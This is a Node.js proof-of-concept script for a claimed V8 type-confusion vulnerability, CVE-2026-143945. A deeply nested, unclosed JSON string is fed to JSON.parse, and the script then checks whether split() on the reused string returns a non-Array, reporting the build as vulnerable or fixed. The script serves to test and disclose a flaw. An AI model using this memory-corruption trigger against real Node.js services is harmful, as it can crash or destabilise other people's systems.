#!/usr/bin/env node
/**
 * CVE-2026-143945 — Local Type Confusion Demonstration
 *
 * Run on Node.js 26.0.0 – 26.15.0 (vulnerable) or 26.15.1+ (fixed).
 * A malformed, deeply-nested JSON parse leaves memory corrupted.
 * Reusing the input string then produces a type confusion in split().
 *
 * Usage: node local_poc.js [depth]
 */

const DEPTH = parseInt(process.argv[2], 10) || 10000;

function buildPayload(depth) {
  // '[1,\n' repeated, ending with '1]' — outer '[' is never closed.
  return "[1,\n".repeat(depth) + "1]";
}

function main() {
  console.log(`[*] Node ${process.version} | V8 ${process.versions.v8}`);
  console.log(`[*] Payload depth: ${DEPTH} (threshold: ~7200)`);

  const payload = buildPayload(DEPTH);

  // Step 1: Trigger the corruption.
  try {
    JSON.parse(payload);
    console.log("[?] JSON.parse did NOT throw — unexpected");
    return;
  } catch (e) {
    console.log(`[1] JSON.parse threw: ${e.name} — caught (this is NOT the bug)`);
  }

  // Step 2: Reuse the SAME string — this is where the corruption manifests.
  const parts = payload.split("\n");
  const isArray = Array.isArray(parts);

  console.log(`[2] split('\\n') on reused string:`);
  console.log(`    typeof   = ${typeof parts}`);
  console.log(`    isArray  = ${isArray}`);
  console.log(`    length   = ${parts.length}`);

  if (!isArray || typeof parts !== "object") {
    console.log("\n[!] VULNERABLE: String.prototype.split() returned a non-Array value.");
    console.log("    The V8 heap is corrupted. This is the type confusion.");
    process.exit(1);
  } else {
    console.log("\n[+] split() returned a proper Array — build appears FIXED.");
    process.exit(0);
  }
}

main();
